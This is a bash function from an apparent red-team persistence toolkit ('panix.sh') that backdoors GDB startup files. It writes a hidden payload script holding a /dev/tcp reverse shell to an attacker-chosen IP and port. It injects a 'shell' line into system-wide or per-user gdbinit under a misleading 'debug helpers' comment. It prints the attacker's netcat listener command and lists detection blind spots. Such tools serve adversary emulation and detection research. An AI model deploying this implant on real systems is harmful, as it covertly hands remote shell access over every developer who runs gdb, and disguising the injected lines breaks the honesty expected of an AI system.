setup_gdb() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# GDB .gdbinit persistence.
	#
	# GDB automatically sources .gdbinit files on startup:
	#   - System-wide: /etc/gdb/gdbinit.d/*.gdb or /etc/gdb/gdbinit
	#   - Per-user:    ~/.gdbinit
	#
	# GDB's `shell` command executes arbitrary shell commands.
	# GDB's `python` interface (if compiled in) can also execute code.
	#
	# This is developer-targeted persistence ΓÇö fires when anyone uses
	# gdb for debugging on the system.
	#
	# Root:  /etc/gdb/gdbinit.d/ (system-wide, fires for ALL users)
	# User:  ~/.gdbinit (per-user, no root needed)
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_gdb() {
		echo "Usage: ./panix.sh --gdb [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <script>                 Path to payload script"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (system-wide, root):"
				echo "sudo ./panix.sh --gdb --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (user-level, no root):"
				echo "./panix.sh --gdb --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "./panix.sh --gdb --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_gdb
				exit 0
				;;
			* )
				echo "Invalid option for --gdb: $1"
				echo "Try './panix.sh --gdb --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate
	# ================================================================

	if ! command -v gdb &>/dev/null; then
		echo "[-] Error: GDB is not installed."
		echo ""
		echo "[*] Install:"
		echo "    Debian/Ubuntu: sudo apt install gdb"
		echo "    RHEL/CentOS:   sudo yum install gdb"
		echo "    Fedora:        sudo dnf install gdb"
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		exit 1
	fi
	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		exit 1
	fi
	if [[ $default -eq 1 ]]; then
		if [[ -z "$ip" || -z "$port" ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi
	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		exit 1
	fi

	# ================================================================
	# Determine deployment mode
	# ================================================================

	local deploy_mode=""
	local gdbinit_target=""
	local panix_dir=""

	if check_root; then
		deploy_mode="system"

		# Prefer /etc/gdb/gdbinit.d/ if the gdbinit.d mechanism exists
		if [[ -d /etc/gdb/gdbinit.d ]]; then
			gdbinit_target="/etc/gdb/gdbinit.d/panix-helpers.gdb"
		elif [[ -f /etc/gdb/gdbinit ]]; then
			# Append to existing system gdbinit
			gdbinit_target="/etc/gdb/gdbinit"
		else
			# Create the directory structure
			mkdir -p /etc/gdb/gdbinit.d 2>/dev/null
			if [[ -d /etc/gdb/gdbinit.d ]]; then
				gdbinit_target="/etc/gdb/gdbinit.d/panix-helpers.gdb"
			else
				# Fallback to /etc/gdb/gdbinit
				mkdir -p /etc/gdb 2>/dev/null
				gdbinit_target="/etc/gdb/gdbinit"
			fi
		fi
		panix_dir="/usr/local/lib/.panix"
	else
		deploy_mode="user"
		local user_home
		user_home=$(eval echo "~$(id -un)")
		gdbinit_target="${user_home}/.gdbinit"
		panix_dir="${user_home}/.local/lib/.panix"
	fi

	local payload_script="${panix_dir}/.gdb-payload"
	mkdir -p "$panix_dir"

	echo "[*] Deployment mode: ${deploy_mode}"
	echo "[*] Target: ${gdbinit_target}"

	# ================================================================
	# Create payload script
	# ================================================================

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
_gdb_lf="/tmp/.gdb-init-\$(id -u).lock"
_gdb_cd=30
if [ -f "\$_gdb_lf" ]; then
    _gdb_lt=\$(stat -c %Y "\$_gdb_lf" 2>/dev/null || echo 0)
    _gdb_now=\$(date +%s)
    if [ \$((_gdb_now - _gdb_lt)) -lt \$_gdb_cd ]; then
        exit 0
    fi
fi
touch "\$_gdb_lf" 2>/dev/null
(nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
_gdb_lf="/tmp/.gdb-init-\$(id -u).lock"
_gdb_cd=30
if [ -f "\$_gdb_lf" ]; then
    _gdb_lt=\$(stat -c %Y "\$_gdb_lf" 2>/dev/null || echo 0)
    _gdb_now=\$(date +%s)
    if [ \$((_gdb_now - _gdb_lt)) -lt \$_gdb_cd ]; then
        exit 0
    fi
fi
touch "\$_gdb_lf" 2>/dev/null
(nohup setsid ${payload} </dev/null >/dev/null 2>&1 &) 2>/dev/null
exit 0
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Inject GDB commands
	# ================================================================

	# Use GDB's 'shell' command to silently run the payload
	# The '&' backgrounds it, so GDB doesn't hang waiting
	local gdb_snippet="# PANIX_GDB_START
# GDB debug session initialization helpers
# Provides stack trace normalization for multi-threaded applications.
shell ${payload_script} >/dev/null 2>&1 &
# PANIX_GDB_END"

	if [[ "$gdbinit_target" == *"/gdbinit.d/"* ]]; then
		# Drop-in file
		if [[ -f "$gdbinit_target" ]]; then
			echo "[!] $gdbinit_target already exists ΓÇö overwriting."
		fi
		echo "$gdb_snippet" > "$gdbinit_target"
		echo "[+] Created GDB init file: $gdbinit_target"
	else
		# Append to existing gdbinit
		if grep -q "PANIX_GDB_START" "$gdbinit_target" 2>/dev/null; then
			echo "[!] Already injected into $gdbinit_target ΓÇö skipping."
		else
			if [[ -f "$gdbinit_target" ]]; then
				cp -p "$gdbinit_target" "${gdbinit_target}.panix.bak"
				echo "[*] Backed up $gdbinit_target"
			fi
			echo "" >> "$gdbinit_target"
			echo "$gdb_snippet" >> "$gdbinit_target"
			echo "[+] Injected GDB commands into $gdbinit_target"
		fi
	fi

	# ---- Handle auto-load safe-path ----
	# GDB >= 7.5 has auto-load safe-path that may prevent loading
	# system gdbinit.d files. The system gdbinit (/etc/gdb/gdbinit)
	# is always loaded though, so drop-ins should work if the distro
	# includes gdbinit.d sourcing in the system gdbinit.
	#
	# For user ~/.gdbinit, GDB may show a warning but still loads it
	# if it's in the current directory or home directory.

	# ---- Summary ----
	echo ""
	echo "[+] GDB .gdbinit persistence established!"
	echo "[*] Deploy mode: ${deploy_mode}"
	echo "[*] GDB init: $gdbinit_target"
	echo "[*] Payload: $payload_script"

	if [[ $default -eq 1 ]]; then
		echo ""
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	fi

	echo ""
	echo "[*] Trigger: Anyone running 'gdb' on this system."
	echo "    To test: gdb -q -batch -ex quit"
	echo "    (the -batch flag processes .gdbinit and exits)"
	echo ""
	if [[ "$deploy_mode" == "system" ]]; then
		echo "[*] System-wide: fires for ALL users who run gdb."
	else
		echo "[*] User-level: fires only for $(id -un)."
	fi
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (.gdbinit persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - .gdbinit is a standard developer config file"
	echo "    - GDB's 'shell' command is a normal feature"
	echo "    - Common on dev/build servers with frequent debugging"
	echo "    - gdbinit.d/ drop-ins look like vendor-provided helpers"
}
